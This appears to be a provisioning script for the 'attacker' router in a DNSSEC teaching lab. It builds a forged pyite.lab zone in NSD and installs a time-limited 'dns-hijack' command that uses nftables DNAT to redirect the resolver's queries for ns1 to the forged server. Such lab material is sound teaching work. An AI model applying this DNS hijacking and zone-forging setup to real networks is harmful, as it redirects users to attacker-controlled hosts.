# attacker: the provider's router on resolver's uplink, which someone has taken over. It routes the
# site's traffic to the Internet LAN like any router. In dnsmail-dnssec-bogus it starts answering the
# questions resolver sends to ns1 itself (dns-hijack, below), from its own name server.
sysctl -qw net.ipv6.conf.all.disable_ipv6=1 net.ipv4.ip_forward=1
for i in eth1 eth2; do ip link set $i mtu 1500; done
ip addr add 10.0.1.1/24 dev eth1
ip addr add 10.0.0.1/24 dev eth2
ip route add 192.168.1.0/24 via 10.0.1.53
# its own name server, with a forged pyite.lab: www points at the attacker's web page (10.0.1.1)
mkdir -p /etc/nsd/forged
cat > /etc/nsd/forged/nsd.conf <<'CONF'
server:
  ip-address: 10.0.1.1
  zonesdir: /etc/nsd/forged
  pidfile: /run/nsd-forged.pid
  username: ""
  database: ""
  verbosity: 1
zone:
  name: "pyite.lab."
  zonefile: pyite.lab.zone
CONF
cat > /etc/nsd/forged/pyite.lab.zone <<'ZONE'
$TTL 60
@      SOA  ns1.pyite.lab. admin.pyite.lab. 99 3600 600 86400 60
@      NS   ns1
ns1    A    10.0.0.4
www    A    10.0.1.1
*      A    10.0.1.1
ZONE
nsd -c /etc/nsd/forged/nsd.conf
# dns-hijack SECONDS: for SECONDS (default 30, at most 120), every DNS question resolver sends to ns1
# (10.0.0.4) is redirected to the forged server above. Only lab addresses; nothing else is touched.
cat > /usr/local/bin/dns-hijack <<'SCRIPT'
#!/bin/sh
t=${1:-30}; [ "$t" -gt 120 ] 2>/dev/null && t=120
[ -f /run/dns-hijack.pid ] && kill "$(cat /run/dns-hijack.pid)" 2>/dev/null
nft delete table ip hijack 2>/dev/null
nft -f - <<'NFT'
table ip hijack {
  chain prerouting {
    type nat hook prerouting priority dstnat;
    ip saddr 10.0.1.53 ip daddr 10.0.0.4 udp dport 53 counter dnat to 10.0.1.1
    ip saddr 10.0.1.53 ip daddr 10.0.0.4 tcp dport 53 counter dnat to 10.0.1.1
  }
}
NFT
conntrack -D -s 10.0.1.53 -d 10.0.0.4 >/dev/null 2>&1
setsid sh -c "sleep $t; nft delete table ip hijack 2>/dev/null; rm -f /run/dns-hijack.pid" </dev/null >/dev/null 2>&1 &
echo $! > /run/dns-hijack.pid
echo "attacker: redirecting resolver's questions for ns1 (10.0.0.4) to the forged zone for $t s"
SCRIPT
chmod +x /usr/local/bin/dns-hijack
